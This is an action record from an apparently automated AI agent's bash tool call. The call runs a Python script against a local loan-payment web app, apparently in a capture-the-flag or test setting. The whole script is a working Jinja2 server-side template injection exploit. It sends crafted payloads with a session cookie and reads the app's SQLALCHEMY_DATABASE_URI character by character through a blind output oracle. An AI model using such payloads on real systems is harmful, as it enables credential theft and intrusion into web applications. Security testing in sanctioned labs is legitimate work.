# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, write python script to file then execute","directly_call_identifier":"write_uri_extract_script","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"\nimport requests, json\n\nurl = 'http://127.0.0.1:32848/total_loan_payments'\nheaders = {'Cookie': 'session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'}\n\ndef build_payload(check_str, code):\n    return \\\"{%%set u='%%c'%%95%%}{%%set val='%%(' ~ 'SQLALCHEMY' ~ u ~ 'DATABASE' ~ u ~ 'URI)s' %% config%%}{%%for c in val%%}{%%if c in '%s'%%}{%%print(%d)%%}{%%else%%}{%%print(9)%%}{%%endif%%}{%%endfor%%}{%%print(7*7)%%}\\\" % (check_str, code)\n\ndef send(payload):\n    params = {'principal': payload, 'payment': '212.47', 'term': '60'}\n    r = requests.get(url, params=params, headers=headers, timeout=10)\n    if r.status_code == 200:\n        return json.loads(r.text.strip())['loan_principal']\n    return 'ERR:%d' % r.status_code\n\n# Test special chars individually to find which 4 are in the unknown set\nspecial_chars = '@=;+*#!?~$^()\u003c\u003e,\\\"/'\nfor ch in special_chars:\n    # Test if this char is one of the 4 unknowns\n    payload = \\\"{%%set u='%%c'%%95%%}{%%set val='%%(' ~ 'SQLALCHEMY' ~ u ~ 'DATABASE' ~ u ~ 'URI)s' %% config%%}{%%for c in val%%}{%%if c in 'sABCDEHILMQRSTUY%%%%'%%}{%%else%%}{%%if c=='%%s%%'%%}{%%print(1)%%}{%%else%%}{%%print(0)%%}{%%endif%%}{%%endif%%}{%%endfor%%}{%%print(7*7)%%}\\\" % ch\n    out = send(payload)\n    if '1' in out and out != '49':\n        print('FOUND: %s -\u003e %s' % (ch, out))\n    elif out == '0000049':\n        pass  # not present\n    else:\n        print('INFO: %s -\u003e %s' % (ch, out))\nprint('Done special char test')\n\"","timeout":90}}
```

